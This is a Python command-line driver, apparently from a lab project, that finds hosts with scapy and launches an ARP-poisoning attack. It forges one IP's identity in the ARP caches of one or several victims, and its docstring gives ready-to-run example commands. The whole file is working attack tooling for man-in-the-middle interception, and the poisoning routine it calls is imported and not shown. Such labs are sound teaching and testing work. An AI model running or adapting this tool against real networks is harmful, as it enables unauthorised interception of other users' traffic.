#!/usr/bin/env python3
"""Non-interactive driver for the lab.

Lets the single-target and multi-target scenarios be run reproducibly, instead
of typing device indices into main.py (whose ordering depends on the order hosts
answer the discovery scan). It exercises the REAL tool code:
discover.discover_devices() to resolve targets, then arp_poisoning.poison_arp().

Examples:
    # single target: poison the SERVER, pretending to be a user (the victim)
    python lab/attack.py --impersonate 172.30.0.20 --targets 172.30.0.10

    # many targets: poison all the USERS, pretending to be the server
    python lab/attack.py --impersonate 172.30.0.10 \
        --targets 172.30.0.20,172.30.0.30,172.30.0.40
"""
import argparse
import logging
import sys

sys.path.insert(0, "/app")  # project root inside the attacker image

from scapy.all import conf, get_if_hwaddr  # noqa: E402

import arp_poisoning  # noqa: E402
import discover  # noqa: E402


def resolve_macs(network: str, wanted_ips: list[str]) -> list[str]:
    by_ip = {d["IP"]: d["MAC"] for d in discover.discover_devices(network)}
    macs = []
    for ip in wanted_ips:
        if ip not in by_ip:
            sys.exit(f"[attack] target {ip} not found on {network}; "
                     f"discovered: {sorted(by_ip)}")
        macs.append(by_ip[ip])
    return macs


def main() -> None:
    p = argparse.ArgumentParser(description="Lab ARP-poisoning driver")
    p.add_argument("--network", default="172.30.0.0/24")
    p.add_argument("--impersonate", required=True,
                   help="the IP whose identity you forge")
    p.add_argument("--targets", required=True,
                   help="comma-separated victim IPs whose caches get poisoned")
    p.add_argument("--rounds", type=int, default=5,
                   help="-1 runs until Ctrl-C")
    p.add_argument("--delay", type=int, default=1)
    args = p.parse_args()

    logging.basicConfig(level=logging.INFO)

    target_ips = args.targets.split(",")
    victim_macs = resolve_macs(args.network, target_ips)
    my_mac = get_if_hwaddr(conf.iface)

    print(f"[attack] impersonating {args.impersonate}")
    print(f"[attack] my mac        {my_mac}")
    for ip, mac in zip(target_ips, victim_macs):
        print(f"[attack] poisoning     {ip} ({mac})")

    arp_poisoning.poison_arp(
        victim_macs, args.impersonate, my_mac, args.rounds, args.delay
    )


if __name__ == "__main__":
    main()
